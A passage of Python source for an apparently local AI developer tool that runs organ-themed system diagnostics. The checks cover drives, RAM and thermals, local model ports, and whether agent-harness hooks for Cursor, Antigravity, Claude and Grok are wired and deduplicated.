        metrics: list[str] = []
        if temp_c is not None:
            metrics.append(f"{temp_c}°C")
        if wear_pct is not None:
            metrics.append(f"{wear_pct}% wear")
        if media_errors > 0:
            metrics.append(f"{media_errors} err")
        elif nvme_log:
            metrics.append("0 err")
        if smart_passed is False:
            metrics.append("FAILED")

        metric_str = ", ".join(metrics) if metrics else "SMART OK"
        summaries.append(f"{model} ({metric_str})")
        drives.append(
            {
                "device": dev_name,
                "model": model,
                "status": drive_status,
                "smart_passed": smart_passed,
                "temp_c": temp_c,
                "wear_pct": wear_pct,
                "media_errors": media_errors,
                "critical_warning": critical_warning,
            }
        )

    details = " • ".join(summaries) if summaries else "No SMART-capable drives detected"
    action = "; ".join(warnings_found) if warnings_found else None

    return {
        "category": "Storage",
        "name": "Storage SMART",
        "status": overall,
        "details": details,
        "latency_ms": round((time.perf_counter() - t0) * 1000.0, 2),
        "smartctl_installed": True,
        "drives": drives,
        "recommended_action": action,
    }


# ---------------------------------------------------------------------------
# Holistic 10-Organ Anatomical Audit & Physiological Reflex Engine
# ---------------------------------------------------------------------------


def _heart_ram_threshold_gb(total_ram_gb: float) -> float:
    """Scale Heart free-RAM threshold by total physical RAM."""
    if total_ram_gb <= 0:
        return 4.0
    if total_ram_gb <= 8.5:
        return 1.0
    if total_ram_gb < 32.0:
        return 2.0
    return 4.0


def check_organ_heart() -> dict[str, Any]:
    """Organ 01: The Heart - System Thermals, Vascular Perfusion RAM Hygiene, and swap state."""
    t0 = time.perf_counter()
    try:
        from whole_body_compute.local.hardware_tier import resolve_hardware_tier
        from whole_body_compute.local.supervisor import default_supervisor

        telem = default_supervisor.get_telemetry()
        tier_spec = resolve_hardware_tier(
            total_ram_gb=getattr(telem, "total_ram_gb", 0.0),
            swap_used_gb=getattr(telem, "swap_used_gb", 0.0),
        )
        perfusion = default_supervisor.get_resident_model_processes()
        pressure = default_supervisor.get_memory_pressure_macos(
            swap_used_gb=telem.swap_used_gb,
            free_ram_gb=telem.free_ram_gb,
            total_ram_gb=telem.total_ram_gb,
        )
        swap_state = pressure.get("swap_state", "clean")
        compressed_gb = float(pressure.get("compressed_gb", 0.0))
        cognitive = default_supervisor.get_cognitive_telemetry()
        csi = float(cognitive.get("csi", 0.0))
        cog_tier = cognitive.get("health_tier", "GREEN")
        cog_steps = cognitive.get("steps", 0)
        reclaimable_gb = perfusion.get("reclaimable_ram_gb", 0.0)
        tachycardic = perfusion.get("tachycardic_processes", [])
        large_procs = perfusion.get("large_processes", []) or []
        lat = round((time.perf_counter() - t0) * 1000.0, 2)
        state = getattr(telem, "thermal_state", "NORMAL")
        total_ram = float(getattr(telem, "total_ram_gb", 0.0) or 0.0)
        free_ram = float(getattr(telem, "free_ram_gb", 0.0) or 0.0)
        ram_threshold_gb = _heart_ram_threshold_gb(total_ram)
        is_8gb_class = 0.0 < total_ram <= 8.5
        is_16gb_class = 8.5 < total_ram < 32.0

        status = "pass"
        if state == "CRITICAL" or swap_state == "thrashing" or not getattr(telem, "is_safe", True) and not is_8gb_class and not is_16gb_class:
            status = "fail"
        elif is_8gb_class or is_16gb_class:
            if free_ram < ram_threshold_gb or (
                state in ("SERIOUS", "HEAVY")
                or tachycardic
                or cog_tier == "RED"
                or swap_state == "elevated"
                or (swap_state == "dormant" and telem.swap_used_gb >= 8.0)
            ):
                status = "warn"
        elif (
            state in ("SERIOUS", "HEAVY")
            or free_ram < ram_threshold_gb
            or tachycardic
            or cog_tier == "RED"
            or swap_state == "elevated"
            or (swap_state == "dormant" and telem.swap_used_gb >= 8.0)
        ):
            status = "warn"
        swap_tag = {
            "clean": "",
            "dormant": " (dormant)",
            "elevated": " (active pressure)",
            "thrashing": " (THRASHING)",
        }.get(swap_state, "")
        reclaim_note = f" • {reclaimable_gb:.1f}GB evictable" if reclaimable_gb > 0 else " • 0GB idle model bloat"
        cog_note = f" • Context CSI {csi:.2f} ({cog_tier})" if cog_steps > 0 else ""
        tachy_note = ""
        if tachycardic:
            tachy_pids = ", ".join(
                f"{p['name']} (PID {p['pid']}, {p.get('cpu_pct', 0):.0f}% CPU)" for p in tachycardic
            )
            tachy_note = f" • [WARN] Autonomic Tachycardia: {tachy_pids}"
        top_note = ""
        if large_procs and swap_state in ("elevated", "thrashing"):
            top_str = ", ".join(
                f"{p.get('name', '?')} {p.get('rss_gb', 0.0):.1f}GB" for p in large_procs[:2]
            )
            top_note = f" • Top: {top_str}"
        detail = (
            f"{state} • {telem.free_ram_gb:.1f}GB RAM free / {telem.total_ram_gb:.1f}GB "
            f"• {telem.swap_used_gb:.1f}GB swap{swap_tag}{reclaim_note}{top_note}{cog_note}{tachy_note}"
        )
        return {
            "organ_num": "01",
            "name": "The Heart",
            "subsystem": "ThermalSupervisor & Perfusion",
            "status": status,
            "details": detail,
            "latency_ms": lat,
            "vital_signs": {
                "thermal_state": state,
                "free_ram_gb": telem.free_ram_gb,
                "total_ram_gb": telem.total_ram_gb,
                "ram_threshold_gb": ram_threshold_gb,
                "swap_used_gb": telem.swap_used_gb,
                "swap_state": swap_state,
                "compressed_gb": compressed_gb,
                "reclaimable_model_ram_gb": reclaimable_gb,
                "tachycardic_processes": tachycardic,
                "large_processes": large_procs,
                "cognitive_csi": csi,
                "cognitive_tier": cog_tier,
                "cognitive_steps": cog_steps,
                "hardware_tier": tier_spec.tier,
                "hardware_tier_spec": tier_spec.to_dict(),
                "is_safe": getattr(telem, "is_safe", True),
                "throttle_reason": getattr(telem, "throttle_reason", None),
            },
        }
    except Exception as exc:
        lat = round((time.perf_counter() - t0) * 1000.0, 2)
        return {
            "organ_num": "01",
            "name": "The Heart",
            "subsystem": "ThermalSupervisor & RAM",
            "status": "warn",
            "details": f"Fallback telemetry: {exc}",
            "latency_ms": lat,
            "vital_signs": {},
        }


def check_organ_skeleton() -> dict[str, Any]:
    """Organ 02: The Skeleton — AF_UNIX IPC, Companion Ports (5141/5142), & Replay Ring."""
    t0 = time.perf_counter()
    ipc = check_ipc_socket()
    bridge = check_companion_bridge()
    lat = round((time.perf_counter() - t0) * 1000.0, 2)
    is_connected = ipc.get("is_connected", False)
    ports_listening = [p for p, ok in bridge.get("ports", {}).items() if ok]
    status = "pass" if is_connected or ports_listening else "warn"

    parts = []
    if is_connected:
        parts.append(f"{ipc.get('latency_ms', 0):.1f}ms RTT")
    else:
        parts.append("socket offline")
    if ports_listening:
        parts.append(f"ports {ports_listening} active")
    else:
        parts.append("ports offline")
    ring_count = ipc.get("replay_ring_count", 0)
    if ring_count:
        parts.append(f"{ring_count} replay turns")

    return {
        "organ_num": "02",
        "name": "The Skeleton",
        "subsystem": "AF_UNIX & Companion Bridge",
        "status": status,
        "details": " • ".join(parts),
        "latency_ms": lat,
        "vital_signs": {
            "socket_connected": is_connected,
            "socket_latency_ms": ipc.get("latency_ms"),
            "ports_listening": ports_listening,
            "replay_ring_count": ring_count,
        },
    }


SECONDARY_BRAINSTEM_PORTS: tuple[tuple[int, str], ...] = (
    (1234, "LM Studio"),
    (8080, "llama.cpp"),
    (8000, "vLLM/MLX-LM"),
)

DEFAULT_TOOLCHAIN_BINARIES: tuple[str, ...] = (
    "uv",
    "rg",
    "ruff",
    "ffmpeg",
    "git",
    "sqlite3",
)


def _probe_secondary_local_ports(
    ports: Sequence[tuple[int, str]] = SECONDARY_BRAINSTEM_PORTS,
    timeout: float = 0.05,
) -> list[dict[str, Any]]:
    """Probe optional secondary local model ports (:1234, :8080, :8000) with fast 50ms socket checks."""
    active: list[dict[str, Any]] = []
    for port, label in ports:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
                sock.settimeout(timeout)
                if sock.connect_ex(("127.0.0.1", port)) == 0:
                    active.append({"port": port, "service": label, "endpoint": f":{port} ({label})"})
        except Exception:
            pass
    return active


def _check_macos_accessibility_trusted() -> bool:
    """Non-intrusively check macOS Accessibility permission via ApplicationServices.AXIsProcessTrusted()."""
    try:
        app_services = ctypes.cdll.LoadLibrary(
            "/System/Library/Frameworks/ApplicationServices.framework/ApplicationServices"
        )
        app_services.AXIsProcessTrusted.restype = ctypes.c_bool
        return bool(app_services.AXIsProcessTrusted())
    except Exception:
        return False


def _validate_antigravity_hooks_schema(data: dict[str, Any]) -> str | None:
    """Return an error string if an Antigravity `hooks.json` has invalid flat-event handler entries."""
    flat_events = ("SessionStart", "PreInvocation", "PostInvocation", "Stop")
    for hook_name, spec in data.items():
        if not isinstance(spec, dict):
            continue
        for ev in flat_events:
            entries = spec.get(ev)
            if not isinstance(entries, list):
                continue
            for idx, entry in enumerate(entries):
                if not isinstance(entry, dict) or not str(entry.get("command") or "").strip():
                    return f'{hook_name}.{ev}[{idx}]: command hook must specify "command"'
    return None


def _check_antigravity_hook_health(
    *,
    agy_cli_log: Path | None = None,
    audit_log_path: Path | None = None,
    agy_activity_ts: float | None = None,
    hooks_json_mtime: float | None = None,
    now_ts: float | None = None,
) -> dict[str, Any]:
    """
    Inspect Antigravity `cli.log` tail for `hooks.json` parse / protojson unmarshal errors
    and verify live Antigravity `pre`/`post` hook heartbeat in `immune_audit.jsonl`.
    """
    now = time.time() if now_ts is None else float(now_ts)
    cli_log = agy_cli_log if agy_cli_log is not None else (Path.home() / ".gemini" / "antigravity" / "cli.log")
    if audit_log_path is not None:
        audit_path = audit_log_path
    else:
        from whole_body_compute.core.env import wbc_data_dir

        audit_path = wbc_data_dir(legacy_fallback=True) / "immune_audit.jsonl"

    parse_error: str | None = None
    protojson_error: str | None = None
    if cli_log.is_file():
        try:
            size = cli_log.stat().st_size
            with cli_log.open("rb") as fh:
                if size <= 98304:
                    tail_lines = fh.read().decode("utf-8", errors="replace").splitlines()
                else:
                    head_bytes = fh.read(32768)
                    fh.seek(size - 65536)
                    tail_bytes = fh.read(65536)
                    tail_lines = (head_bytes + b"\n" + tail_bytes).decode("utf-8", errors="replace").splitlines()
            for ln in reversed(tail_lines):
                if parse_error is None and "Failed to parse hooks file" in ln and (
                    "whole-body-immune-gate" in ln or "hooks.json" in ln
                ):
                    parse_error = ln.strip()[:220]
                if protojson_error is None and "whole-body-immune-gate" in ln and (
                    "failed to unmarshal result from hook" in ln or "unknown field" in ln
                ):
                    protojson_error = ln.strip()[:220]
                if parse_error and protojson_error:
                    break
        except OSError:
            pass

    last_agy_hook_ts = 0.0
    if audit_path.is_file():
        try:
            size = audit_path.stat().st_size
            with audit_path.open("rb") as fh:
                if size > 65536:
                    fh.seek(size - 65536)
                tail_lines = fh.read().decode("utf-8", errors="replace").splitlines()
            for ln in reversed(tail_lines):
                if '"phase"' not in ln:
                    continue
                try:
                    ev = json.loads(ln)
                except json.JSONDecodeError:
                    continue
                if not isinstance(ev, dict):
                    continue
                phase = str(ev.get("phase") or "").lower()
                harness = str(ev.get("harness_name") or "").lower()
                if phase in ("pre", "post", "pre-invocation", "pre_invocation") and harness in (
                    "",
                    "antigravity",
                    "generic",
                ):
                    ts_val = float(ev.get("timestamp") or 0.0)
                    if ts_val > last_agy_hook_ts:
                        last_agy_hook_ts = ts_val
                        break
        except OSError:
            pass

    if agy_activity_ts is None:
        conv_db = Path.home() / ".gemini" / "antigravity" / "conversation_summaries.db"
        if conv_db.is_file():
            try:
                agy_activity_ts = conv_db.stat().st_mtime
            except OSError:
                agy_activity_ts = 0.0
        else:
            agy_activity_ts = 0.0

    # If a fresh Antigravity hook fired after hooks.json was repaired, clear startup parse warning.
    if parse_error and hooks_json_mtime and last_agy_hook_ts >= hooks_json_mtime:
        parse_error = None

    agy_active_recently = agy_activity_ts > 0.0 and (now - agy_activity_ts) <= 6 * 3600.0
    agy_hooks_silent = bool(
        agy_active_recently
        and (last_agy_hook_ts <= 0.0 or (agy_activity_ts - last_agy_hook_ts) > 6 * 3600.0)
    )

    healthy = not parse_error and not protojson_error and not agy_hooks_silent
    return {
        "healthy": healthy,
        "parse_error": parse_error,
        "protojson_error": protojson_error,
        "agy_hooks_silent": agy_hooks_silent,
        "last_agy_hook_ts": last_agy_hook_ts,
        "agy_activity_ts": agy_activity_ts,
    }


_CURSOR_WBC_MARKERS: tuple[str, ...] = (
    "body-immune-hook",
    "body_immune_hook",
    "immune-hook",
    "whole_body_compute.organs.immune",
    "whole-body-compute.organs.immune",
)


def _cursor_val_has_wbc(val: Any) -> bool:
    if isinstance(val, dict):
        cmd = str(val.get("command", ""))
        if cmd and any(m in cmd for m in _CURSOR_WBC_MARKERS):
            return True
        return any(_cursor_val_has_wbc(v) for v in val.values())
    if isinstance(val, list):
        return any(_cursor_val_has_wbc(item) for item in val)
    return False


def _inspect_cursor_hooks_file(path: Path) -> tuple[bool, bool]:
    """Return `(has_wbc_hooks, has_mixed_legacy_and_modern)` for a Cursor `hooks.json`."""
    if not path.is_file():
        return False, False
    try:
        cdata = json.loads(path.read_text(encoding="utf-8"))
    except Exception:
        return False, False
    if not isinstance(cdata, dict):
        return False, False
    hooks_obj = cdata.get("hooks")
    has_modern = isinstance(hooks_obj, dict) and (
        _cursor_val_has_wbc(hooks_obj.get("preToolUse"))
        or _cursor_val_has_wbc(hooks_obj.get("postToolUse"))
    )
    has_legacy = (
        ("whole-body-immune-gate" in cdata and _cursor_val_has_wbc(cdata.get("whole-body-immune-gate")))
        or any(_cursor_val_has_wbc(cdata.get(k)) for k in ("PreToolUse", "PostToolUse", "beforeReadFile", "beforeShellExecution"))
    )
    return (has_modern or has_legacy), (has_modern and has_legacy)


def _strip_wbc_from_cursor_item(item: Any) -> tuple[Any | None, int]:
    """Strip WBC entries from a single hook item, preserving custom nested hooks."""
    if isinstance(item, dict) and isinstance(item.get("hooks"), list):
        kept_sub: list[Any] = []
        removed = 0
        for sub in item["hooks"]:
            if _cursor_val_has_wbc(sub):
                removed += 1
            else:
                kept_sub.append(sub)
        if removed:
            if not kept_sub:
                return None, removed
            updated = dict(item)
            updated["hooks"] = kept_sub
            return updated, removed
        return item, 0
    if _cursor_val_has_wbc(item):
        return None, 1
    return item, 0


def _strip_wbc_from_cursor_list(items: list[Any]) -> tuple[list[Any], int]:
    kept: list[Any] = []
    removed = 0
    for item in items:
        cleaned, item_removed = _strip_wbc_from_cursor_item(item)
        removed += item_removed
        if cleaned is not None:
            kept.append(cleaned)
    return kept, removed


def _strip_wbc_cursor_entries(
    data: dict[str, Any],
    *,
    remove_modern: bool,
    remove_legacy: bool,
) -> int:
    """Remove duplicate WBC hook entries from a Cursor hooks dict in place, preserving custom hooks."""
    removed_count = 0
    legacy_keys = ("PreToolUse", "PostToolUse", "beforeReadFile", "beforeShellExecution")

    if remove_legacy:
        gate_val = data.get("whole-body-immune-gate")
        if gate_val is not None and (not gate_val or _cursor_val_has_wbc(gate_val)):
            data.pop("whole-body-immune-gate", None)
            removed_count += 1
        for lk in legacy_keys:
            if lk not in data:
                continue
            val = data[lk]
            if isinstance(val, list):
                kept, rem = _strip_wbc_from_cursor_list(val)
                removed_count += rem
                if kept:
                    data[lk] = kept
                else:
                    data.pop(lk, None)
            elif _cursor_val_has_wbc(val):
                data.pop(lk, None)
                removed_count += 1

    hooks_obj = data.get("hooks")
    if isinstance(hooks_obj, dict):
        target_keys = list(hooks_obj.keys()) if remove_modern else [k for k in legacy_keys if k in hooks_obj]
        for hk in target_keys:
            hval = hooks_obj.get(hk)
            if isinstance(hval, list):
                kept, rem = _strip_wbc_from_cursor_list(hval)
                removed_count += rem
                if kept:
                    hooks_obj[hk] = kept
                else:
                    hooks_obj.pop(hk, None)
            elif _cursor_val_has_wbc(hval):
                hooks_obj.pop(hk, None)
                removed_count += 1
        if not hooks_obj and remove_modern:
            data.pop("hooks", None)

    return removed_count


def dedupe_cursor_hooks(
    workspace_root: Path | None = None,
    home_dir: Path | None = None,
) -> dict[str, Any]:
    """Safely remove duplicate WBC `body-immune-hook` entries from workspace `.cursor/hooks.json`."""
    import tempfile

    ws_root = (workspace_root or Path.cwd()).resolve()
    home_root = (home_dir or Path.home()).resolve()
    ws_cursor_path = ws_root / ".cursor" / "hooks.json"
    global_cursor_path = home_root / ".cursor" / "hooks.json"

    if not ws_cursor_path.is_file():
        return {
            "status": "skipped",
            "removed_count": 0,
            "path": str(ws_cursor_path),
            "message": f"No workspace .cursor/hooks.json found at {ws_cursor_path}.",
        }

    try:
        same_cursor_file = ws_cursor_path.resolve() == global_cursor_path.resolve()
    except OSError:
        same_cursor_file = False

    if same_cursor_file:
        return {
            "status": "skipped",
            "removed_count": 0,
            "path": str(ws_cursor_path),
            "message": "Workspace and global .cursor/hooks.json resolve to the same file.",
        }

    try:
        cdata = json.loads(ws_cursor_path.read_text(encoding="utf-8"))
    except Exception:
        return {
            "status": "skipped",
            "removed_count": 0,
            "path": str(ws_cursor_path),
            "message": f"Could not parse workspace .cursor/hooks.json at {ws_cursor_path}.",
        }

    if not isinstance(cdata, dict):
        return {
            "status": "skipped",
            "removed_count": 0,
            "path": str(ws_cursor_path),
            "message": f"Workspace .cursor/hooks.json at {ws_cursor_path} is not a JSON object.",
        }

    ws_has_wbc, ws_mixed = _inspect_cursor_hooks_file(ws_cursor_path)
    global_has_wbc, _ = _inspect_cursor_hooks_file(global_cursor_path)

    if not ((ws_has_wbc and global_has_wbc) or ws_mixed):
        return {
            "status": "ok",
            "removed_count": 0,
            "path": str(ws_cursor_path),
            "message": "No duplicate Cursor WBC hooks found.",
        }

    removed_count = _strip_wbc_cursor_entries(
        cdata,
        remove_modern=bool(ws_has_wbc and global_has_wbc),
        remove_legacy=True,
    )
    if removed_count <= 0:
        return {
            "status": "ok",
            "removed_count": 0,
            "path": str(ws_cursor_path),
            "message": "No duplicate Cursor WBC hooks found.",
        }

    serialized = json.dumps(cdata, indent=2) + "\n"
    fd, tmp_name = tempfile.mkstemp(
        prefix=".hooks.",
        suffix=".tmp",
        dir=str(ws_cursor_path.parent),
    )
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as fh:
            fh.write(serialized)
        os.replace(tmp_name, ws_cursor_path)
    except Exception:
        try:
            os.unlink(tmp_name)
        except OSError:
            pass
        raise

    return {
        "status": "fixed",
        "removed_count": removed_count,
        "path": str(ws_cursor_path),
        "message": f"Removed {removed_count} duplicate WBC hook entry(s) from {ws_cursor_path}.",
    }


def _check_workspace_hooks_wired(workspace: Path | None = None) -> dict[str, Any]:
    """Check whether `.agents/hooks.json` (and `.claude/settings.local.json` if present) is wired in CWD."""
    cwd = (workspace or Path.cwd()).resolve()
    agents_hooks_path = cwd / ".agents" / "hooks.json"
    claude_settings_path = cwd / ".claude" / "settings.local.json"

    agents_wired = False
    agents_schema_error: str | None = None
    if agents_hooks_path.is_file():
        try:
            data = json.loads(agents_hooks_path.read_text(encoding="utf-8"))
            if isinstance(data, dict) and (
                "whole-body-immune-gate" in data or "PreToolUse" in data
            ):
                agents_schema_error = _validate_antigravity_hooks_schema(data)
                if not agents_schema_error:
                    agents_wired = True
        except Exception:
            pass
    if not agents_wired and not agents_schema_error and workspace is None:
        global_hooks_path = Path.home() / ".gemini" / "config" / "hooks.json"
        if global_hooks_path.is_file():
            try:
                gdata = json.loads(global_hooks_path.read_text(encoding="utf-8"))
                if isinstance(gdata, dict) and (
                    "whole-body-immune-gate" in gdata or "PreToolUse" in gdata
                ):
                    agents_schema_error = _validate_antigravity_hooks_schema(gdata)
                    if not agents_schema_error:
                        agents_wired = True
            except Exception:
                pass

    claude_wired = False
    if claude_settings_path.is_file():
        try:
            data = json.loads(claude_settings_path.read_text(encoding="utf-8"))
            if isinstance(data, dict) and "PreToolUse" in data.get("hooks", {}):
                claude_wired = True
        except Exception:
            pass

    ws_cursor_path = cwd / ".cursor" / "hooks.json"
    global_cursor_path = Path.home() / ".cursor" / "hooks.json"
    ws_cursor_has_wbc, ws_cursor_mixed = _inspect_cursor_hooks_file(ws_cursor_path)
    try:
        same_cursor_file = ws_cursor_path.resolve() == global_cursor_path.resolve()
    except OSError:
        same_cursor_file = False
    if same_cursor_file:
        global_cursor_has_wbc, global_cursor_mixed = False, False
    else:
        global_cursor_has_wbc, global_cursor_mixed = _inspect_cursor_hooks_file(global_cursor_path)

    cursor_wired = ws_cursor_has_wbc or global_cursor_has_wbc
    cursor_duplicate_hooks_warning = (
        (ws_cursor_has_wbc and global_cursor_has_wbc)
        or ws_cursor_mixed
        or global_cursor_mixed
    )

    cursor_mcp_wired = False
    cursor_mcp_path = Path.home() / ".cursor" / "mcp.json"
    if cursor_mcp_path.is_file():
        try:
            mdata = json.loads(cursor_mcp_path.read_text(encoding="utf-8"))
            mservers = mdata.get("mcpServers", {}) if isinstance(mdata, dict) else {}
            if isinstance(mservers, dict) and "wbc-local-agents" in mservers:
                cursor_mcp_wired = True
        except Exception:
            pass

    grok_build_detected = (
        Path("/Applications/Grok Build.app").exists()
        or (Path.home() / "Applications" / "Grok Build.app").exists()
        or (Path.home() / ".grok" / "build-desktop").is_dir()
        or (Path.home() / ".grok" / "agent-host-daemon").is_dir()
        or shutil.which("grok-build") is not None
    )
    grok_bot_detected = (Path.home() / ".grokbot" / "settings.json").is_file()

    hooks_wired = agents_wired or claude_wired or cursor_wired
    hooks_tag = (
        "hooks:invalid_schema"
        if agents_schema_error
        else ("hooks:wired" if hooks_wired else "hooks:unwired")
    )
    return {
        "hooks_wired": hooks_wired,
        "agents_hooks_wired": agents_wired,
        "agents_hooks_schema_error": agents_schema_error,
        "claude_hooks_wired": claude_wired,
        "cursor_hooks_wired": cursor_wired,
        "cursor_duplicate_hooks_warning": cursor_duplicate_hooks_warning,
        "cursor_mcp_wired": cursor_mcp_wired,
        "grok_build_detected": grok_build_detected,
        "grok_bot_detected": grok_bot_detected,
        "hooks_tag": hooks_tag,
    }


def check_grok_build_native(home_dir: Path | None = None) -> dict[str, Any]:
    """Inspect native `~/.grok/build-desktop` & `~/.grok/agent-host-daemon` wiring and health."""
    from whole_body_compute.finops.grok_build_audit import inspect_grok_build_native

    info = inspect_grok_build_native(home_dir=home_dir, days=30)
    if not info.get("installed"):
        return {
            "name": "Grok Build Native",
            "category": "Harness Integration",
            "status": "pass",
            "details": "Not installed (~/.grok not present)",
            "installed": False,
        }

    mcp = info.get("mcp") or {}
    skills = info.get("host_skills") or {}
    totals = info.get("totals") or {}
    daemon = info.get("daemon") or {}

    issues: list[str] = []
    if not mcp.get("wbc_local_agents_approved"):
        issues.append("wbc-local-agents missing from mcp-approvals.json")
    if not mcp.get("wbc_receipt_approved"):
        issues.append("wbc-receipt missing from mcp-approvals.json")
    if mcp.get("origin_mcp_disabled"):
        issues.append("plugin-mcp/origin-mcp.json is disabled")
    if not skills.get("wbc_skills_present"):
        issues.append("WBC skills missing from host-skills.json")

    status = "warn" if issues else "pass"
    ver = daemon.get("cursor_version") or "unknown"
    summary = (
        f"daemon v{ver}, {totals.get('sessions', 0)} sessions (30d), "
        f"approvals={mcp.get('approved_count', 0)}, skills={skills.get('total_skills', 0)}"
    )
    if issues:
        summary = f"{summary} — {', '.join(issues)}"
    out: dict[str, Any] = {
        "name": "Grok Build Native",
        "category": "Harness Integration",
        "status": status,
        "details": summary,
        "installed": True,
        "issues": issues,
        "telemetry": {
            "daemon": daemon,
            "mcp": mcp,
            "host_skills": skills,
            "byok": info.get("byok") or {},
            "totals": totals,
        },
    }
    if issues:
        out["recommended_action"] = "Run `body begin` to wire ~/.grok/build-desktop skills & MCP approvals."
    return out


def check_grok_bot_health(home_dir: Path | None = None) -> dict[str, Any]:
    """Inspect Grok Bot (`~/.grokbot/settings.json` & `sand` persistence) health & MCP tuning."""
    from whole_body_compute.finops.grok_audit import inspect_grok_bot_telemetry

    info = inspect_grok_bot_telemetry(home_dir=home_dir, days=30)
    if not info.get("installed"):
        return {
            "name": "Grok Bot (sand)",
            "category": "Harness Integration",
            "status": "pass",
            "details": "Not installed (~/.grokbot not present)",
            "installed": False,
        }

    ds = info.get("desktop_status") or {}
    settings = info.get("settings") or {}
    paths_meta = info.get("paths") or {}
    totals = info.get("totals") or {}

    issues: list[str] = []
    if not settings.get("wbcMcpInstructionsTuned"):
        issues.append("mcpCustomInstructionsByServerId missing wbc-local-agents tuning")
    disabled_map = settings.get("mcpDisabledToolsByServerId") or {}
    disabled_wbc: list[str] = []
    if isinstance(disabled_map, dict):
        for srv_id, tools in disabled_map.items():
            if ("wbc" in str(srv_id).lower() or "local-agents" in str(srv_id).lower()) and isinstance(tools, list):
                disabled_wbc.extend(str(t) for t in tools if str(t or "").strip())
    if disabled_wbc:
        issues.append(f"disabled WBC tools: {', '.join(disabled_wbc)}")

    app_ver = ds.get("appVersion") or "unknown"
    status = "warn" if issues else "pass"
    summary = (
        f"sand v{app_ver}, blobs={paths_meta.get('blobs_scanned', 0)}, "
        f"turns={totals.get('turns', 0)}, voice={totals.get('voice_call_minutes', 0.0)}m, "
        f"mcpBoxServers={settings.get('mcpBoxServersCount', 0)}"
    )
    if issues:
        summary = f"{summary} — {', '.join(issues)}"
    out: dict[str, Any] = {
        "name": "Grok Bot (sand)",
        "category": "Harness Integration",
        "status": status,
        "details": summary,
        "installed": True,
        "app_version": app_ver,
        "issues": issues,
        "settings": settings,
        "host_capabilities": info.get("host_capabilities") or [],
        "schema_versions": info.get("schema_versions") or {},
    }
    if issues:
        out["recommended_action"] = "Run `body begin` to tune ~/.grokbot/settings.json MCP instructions."
    return out


def check_developer_toolchain(
    binaries: Sequence[str] = DEFAULT_TOOLCHAIN_BINARIES,
) -> dict[str, Any]:
    """Auto-check developer CLI binaries (`uv`, `rg`, `ruff`, `ffmpeg`, `git`, `sqlite3`) via `shutil.which`."""
    resolved: dict[str, str | None] = {name: shutil.which(name) for name in binaries}
    installed = [name for name, path in resolved.items() if path]
    missing = [name for name, path in resolved.items() if not path]
    total = len(binaries)
    count = len(installed)
    status = "pass" if count == total else ("warn" if count > 0 else "fail")
    summary = (
        f"{count}/{total} tools ({', '.join(installed)})"
        if installed
        else f"0/{total} tools"
    )
    return {
        "binaries": resolved,
        "installed": installed,
        "missing": missing,
        "installed_count": count,
        "total_count": total,
        "status": status,
        "summary": summary,
    }


def check_organ_brainstem() -> dict[str, Any]:
    """Organ 02: The Brainstem - Local Metal (:9379 / Ollama), SpecialistRouter (:9380) & Radix KV-Cache."""
    t0 = time.perf_counter()
    mlx_online = False
    mlx_model = None
    tok_s = None
    prefill_tok_s = None
    ttfb_ms = None
    try:
        req = urllib.request.Request("http://127.0.0.1:9379/health", method="GET")
        with urllib.request.urlopen(req, timeout=0.1) as resp:
            if resp.status == 200:
                data = json.loads(resp.read().decode("utf-8", errors="replace"))
                mlx_online = True
                models = data.get("mlx_metal_models", [])
                mlx_model = models[0] if models else "body-coder-mlx"
                last_m = data.get("mlx_worker", {}).get("last_metrics", {})
                tok_s = last_m.get("tok_per_s")
                prefill_tok_s = last_m.get("prefill_tok_per_s")
                ttfb_ms = last_m.get("ttfb_ms")
    except Exception:
        pass

    router_online = False
    try:
        req_r = urllib.request.Request("http://127.0.0.1:9380/health", method="GET")
        with urllib.request.urlopen(req_r, timeout=0.05) as resp_r:
            if resp_r.status == 200:
                router_online = True
    except Exception:
        pass

    radix_hash = "cold"
    try:
        from whole_body_compute.local.radix_cache import RadixKVCacheManager

        stats = RadixKVCacheManager().get_cache_stats()
        radix_hash = stats.prefix_digest[:10] if (stats and stats.prefix_digest) else "cold"
    except Exception:
        pass

    ollama_check = check_local_llm_warmth(timeout=0.1)
    warm_models = ollama_check.get("warm_models", [])
    secondary_active = _probe_secondary_local_ports()
    secondary_labels = [p["endpoint"] for p in secondary_active]
    lat = round((time.perf_counter() - t0) * 1000.0, 2)

    fix_hint = ""
    if mlx_online:
        status = "pass"
        speed_parts = []
        if tok_s:
            speed_parts.append(f"{tok_s} tok/s")
        if prefill_tok_s:
            speed_parts.append(f"prefill {prefill_tok_s} tok/s")
        if ttfb_ms:
            speed_parts.append(f"TTFT {ttfb_ms}ms")
        speed_note = f" ({' • '.join(speed_parts)})" if speed_parts else ""
        details = f"{mlx_model} warm on :9379{speed_note}"
        if warm_models:
            details += f" • Ollama: {', '.join(warm_models[:2])}"
        if secondary_labels:
            details += f" • Secondary: {', '.join(secondary_labels)}"
    elif warm_models:
        status = "pass"
        details = f"Ollama warm: {', '.join(warm_models[:2])} (:9379 cold)"
        if secondary_labels:
            details += f" • Secondary: {', '.join(secondary_labels)}"
    elif secondary_labels:
        status = "pass"
        details = f"Secondary local server warm: {', '.join(secondary_labels)} (:9379 cold)"
    else:
        status = "warn"
        fix_hint = "Run `body bootstrap` or `ollama pull qwen2.5-coder:1.5b` (4-bit model, fits 8GB unified memory)"
        details = f"Local models cold on disk (:9379 & Ollama offline) - {fix_hint}"

    hw_accel_info: dict[str, Any] = {}
    try:
        from whole_body_compute.local.metal_accel import get_hardware_accel_status

        hw_st = get_hardware_accel_status()
        hw_accel_info = hw_st.to_dict()
        if hw_st.metal_fused_kernels_ready:
            details += f" • 3-Organ Accel: {hw_st.gpu_name}"
    except Exception:
        pass

    storage_route_info: dict[str, Any] = {}
    try:
        from whole_body_compute.local.bootstrap import ensure_hot_warm_storage_routes

        storage_route_info = ensure_hot_warm_storage_routes()
        if storage_route_info.get("external_mounted"):
            details += (
                f" • Storage: DOCKED (/Volumes/Local Models • {storage_route_info.get('external_free_gb', 0):.0f}GB free"
                f" + {len(storage_route_info.get('hot_models', []))} Hot Internal)"
            )
        else:
            details += (
                f" • Storage: UNPLUGGED (Hot Internal NVMe • {len(storage_route_info.get('hot_models', []))} models active)"
            )
    except Exception:
        pass

    hw_tier_info: dict[str, Any] = {}
    try:
        from whole_body_compute.local.hardware_tier import resolve_hardware_tier

        tier_spec = resolve_hardware_tier()
        hw_tier_info = tier_spec.to_dict()
        details += f" • Tier: {tier_spec.summary_line()}"
    except Exception:
        pass

    scout_health: dict[str, Any] = {}
    try:
        scout_health = check_local_scout_health(timeout=0.15)
